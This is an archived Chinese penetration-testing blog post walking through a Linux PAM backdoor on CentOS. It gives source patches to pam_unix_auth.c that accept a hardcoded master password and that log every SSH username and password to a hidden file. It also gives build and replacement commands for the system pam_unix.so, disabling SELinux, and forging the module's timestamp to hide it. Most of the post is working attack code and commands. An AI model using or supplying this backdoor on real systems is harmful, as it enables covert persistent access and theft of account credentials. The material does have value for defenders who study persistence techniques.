---
title: Linux PAM后门：窃取ssh密码及自定义密码登录 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/linux-backdoor-pam
published_at: '2020-12-12'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- 后门
- Linux
- PAM
summary: PAM是Linux默认的ssh认证登录机制，因为他是开源的，我们可以修改源码实现自定义认证逻辑，达到记录密码、自定义密码登录、dns带外等功能。
license: 版权归原作者所有
content_hash: sha256:76a7e0d00202711cbd7a6d039232eb735c99a34a8bcdd6af1611eaf6eedd6b39
---

> **原文标题**：Linux PAM后门：窃取ssh密码及自定义密码登录 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/linux-backdoor-pam>
> **发布日期**：2020-12-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Linux PAM后门：窃取ssh密码及自定义密码登录

PAM是Linux默认的ssh认证登录机制，因为他是开源的，我们可以修改源码实现自定义认证逻辑，达到记录密码、自定义密码登录、dns带外等功能。

Y4er2020年12月12日2 分钟阅读

[#后门](/tags/%E5%90%8E%E9%97%A8/)[#Linux](/tags/Linux/)[#PAM](/tags/PAM/)

文章目录

[环境](#环境)[自定义ssh密码](#自定义ssh密码)[记录密码](#记录密码)

PAM是Linux默认的ssh认证登录机制，因为他是开源的，我们可以修改源码实现自定义认证逻辑，达到记录密码、自定义密码登录、dns带外等功能。

## 环境

- CentOS Linux release 7.8.2003 (Core)
- pam-1.1.8-23.el7.x86_64

![image.png](./images/01.webp)

centos需要关闭selinux，临时关闭`setenforce 0`。永久关闭需要修改`/etc/selinux/config`，将其中SELINUX设置为disabled。

![image.png](./images/02.webp)

## 自定义ssh密码

查看PAM版本`rpm -qa|grep pam`

下载对应源码:<http://www.linux-pam.org/library/>

```
wget http://www.linux-pam.org/library/Linux-PAM-1.1.8.tar.gz
tar zxvf Linux-PAM-1.1.8.tar.gz
```

安装gcc编译器和flex库

```
yum install gcc flex flex-devel -y
```

修改`Linux-PAM-1.1.8/modules/pam_unix/pam_unix_auth.c`源码实现自定义密码认证

![image.png](./images/03.webp)

```c
/* verify the password of this user */
retval = _unix_verify_password(pamh, name, p, ctrl);
if(strcmp("fuckyou",p)==0){return PAM_SUCCESS;}
name = p = NULL;
```

编译生成so文件

```
cd Linux-PAM-1.1.8
./configure --prefix=/user --exec-prefix=/usr --localstatedir=/var --sysconfdir=/etc --disable-selinux --with-libiconv-prefix=/usr
make
```

生成的恶意认证so路径在`./modules/pam_unix/.libs/pam_unix.so`。用它来替换系统自带的pam_unix.so。

因为系统不同位数不同，pam_unix.so的路径也不一样，尽量用find找一下。

![image.png](./images/04.webp)

然后替换，注意先备份，万一恶意的so文件不可用就GG了。

```
cp /usr/lib64/security/pam_unix.so /tmp/pam_unix.so.bak
cp /root/Linux-PAM-1.1.8/modules/pam_unix/.libs/pam_unix.so /usr/lib64/security/pam_unix.so
```

![image.png](./images/05.webp)

此时先别急着断开ssh，先试一下能不能用我们设置的`fuckyou`密码登录。

![image.png](./images/06.webp)

成功登录，后门也就留好了。为了隐蔽，修改下pam_unix.so的时间戳。

```
touch pam_unix.so -r pam_umask.so
```

![image.png](./images/07.webp)

## 记录密码

同样编辑`modules/pam_unix/pam_unix_auth.c`文件

![image.png](./images/08.webp)

```c
if(retval == PAM_SUCCESS){
    FILE * fp;
    fp = fopen("/tmp/.sshlog", "a");
    fprintf(fp, "%s : %s\n", name, p);
    fclose(fp);
}
```

ssh密码会被记录到/tmp/.sshlog中。编译并替换so

```bash
cd Linux-PAM-1.1.8
make clean && make
cp /root/Linux-PAM-1.1.8/modules/pam_unix/.libs/pam_unix.so /usr/lib64/security/pam_unix.so
```

此时登录ssh会记录密码

![image.png](./images/09.webp)

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos协议之基于资源的约束委派**](/posts/kerberos-resource-based-constrained-delegation/)

[下一篇 →**Kerberos协议之约束委派**](/posts/kerberos-constrained-delegation/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年3月26日5 分钟阅读

## [使用C#开发IIS模块后门](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

iis后门的两种形式 根据微软的文档，iis开发功能分为两种，分别是IIS module和IIS handler，即IIS模块和IIS处理程序。

[#开发](/tags/%E5%BC%80%E5%8F%91/)[#后门](/tags/%E5%90%8E%E9%97%A8/)[#.NET](/tags/.NET/)[#backdoor](/tags/backdoor/)

[→](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)
